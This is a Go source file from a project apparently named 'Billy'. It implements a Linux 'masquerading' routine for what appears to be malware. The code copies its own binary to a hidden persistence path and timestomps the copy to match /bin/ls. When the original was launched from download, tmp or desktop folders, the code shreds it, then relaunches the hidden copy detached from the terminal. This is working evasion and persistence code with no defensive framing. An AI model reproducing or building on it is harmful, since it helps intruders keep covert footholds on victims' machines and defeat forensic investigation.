//go:build linux
// +build linux

package masquerading

import (
	"Billy/domain/constants"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
)

type linuxMasquerading struct{}

func newMasquerading() Masquerading {
	return &linuxMasquerading{}
}

func (m *linuxMasquerading) MigrateAndHide(originalPath string) error {
	err := os.MkdirAll(constants.PersistenceDir_Linux, 0700)
	if err != nil {
		return err
	}

	selfData, err := os.ReadFile(originalPath)
	if err != nil {
		return err
	}

	tempPath := filepath.Join(constants.PersistenceDir_Linux, constants.PersistenceName_Linux)
	err = os.WriteFile(tempPath, selfData, 0755)
	if err != nil {
		return err
	}

	os.Remove(constants.HiddenPath_Linux)
	err = os.Rename(tempPath, constants.HiddenPath_Linux)
	if err != nil {
		os.WriteFile(constants.HiddenPath_Linux, selfData, 0755)
		os.Remove(tempPath)
	}

	exec.Command("touch", "-r", "/bin/ls", constants.HiddenPath_Linux).Run()

	if strings.Contains(strings.ToLower(originalPath), "download") ||
		strings.Contains(strings.ToLower(originalPath), "tmp") ||
		strings.Contains(strings.ToLower(originalPath), "desktop") {

		exec.Command("shred", "-u", "-z", originalPath).Run()
		os.Remove(originalPath)
	}

	cmd := exec.Command(constants.HiddenPath_Linux)
	cmd.Stdin = nil
	cmd.Stdout = nil
	cmd.Stderr = nil

	cmd.SysProcAttr = &syscall.SysProcAttr{
		Setsid: true,
	}

	err = cmd.Start()
	if err != nil {
		return err
	}

	if cmd.Process != nil {
		cmd.Process.Release()
	}

	return nil
}
